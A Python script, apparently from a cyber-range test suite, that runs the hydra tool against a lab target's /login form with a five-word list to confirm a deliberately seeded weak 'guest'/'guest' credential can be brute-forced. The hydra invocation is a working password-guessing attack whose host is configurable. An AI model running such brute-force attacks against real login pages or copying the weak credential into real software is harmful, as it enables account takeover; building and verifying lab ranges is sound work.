#!/usr/bin/env python3
"""Genuinely invoke the `hydra` CLI against the range-target's /login form and confirm hydra itself
recovers the seeded `guest`/`guest` credential (VULNERABILITY 6: login rate-limit/brute-force
weakness, T1110.001). Takes the target host and port as argv[1]/argv[2] (default 127.0.0.1 / 8080).
Prints HYDRA-PROOF-OK and exits 0 on success; otherwise prints a diagnostic and exits non-zero.
"""
import os
import subprocess
import sys
import tempfile

USERNAME = "guest"
# A small bounded wordlist that brackets the real, intentionally weak seeded password ("guest").
WORDLIST = ["letmein123", "password1", "guest", "qwerty123", "changeme1"]


def main() -> int:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = sys.argv[2] if len(sys.argv) > 2 else "8080"
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as wf:
        wf.write("\n".join(WORDLIST) + "\n")
        wordlist_path = wf.name
    # Run hydra from a clean working directory so a leftover hydra.restore file never makes it
    # silently skip already-tried pairs across runs.
    workdir = tempfile.mkdtemp(prefix="hydra-range-")
    try:
        cmd = [
            "hydra",
            "-l", USERNAME,
            "-P", wordlist_path,
            "-s", str(port),
            "-t", "4",
            "-I",
            host,
            "http-post-form",
            f"/login:username=^USER^&password=^PASS^:F=invalid credentials",
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120, cwd=workdir, stdin=subprocess.DEVNULL)
        out = proc.stdout + proc.stderr
        if f"login: {USERNAME}   password: {USERNAME}" in out or "valid password found" in out.lower():
            print("HYDRA-PROOF-OK")
            print(out[-2000:])
            return 0
        print("HYDRA-PROOF-FAILED", file=sys.stderr)
        print(out[-4000:], file=sys.stderr)
        return 1
    finally:
        os.unlink(wordlist_path)


if __name__ == "__main__":
    sys.exit(main())
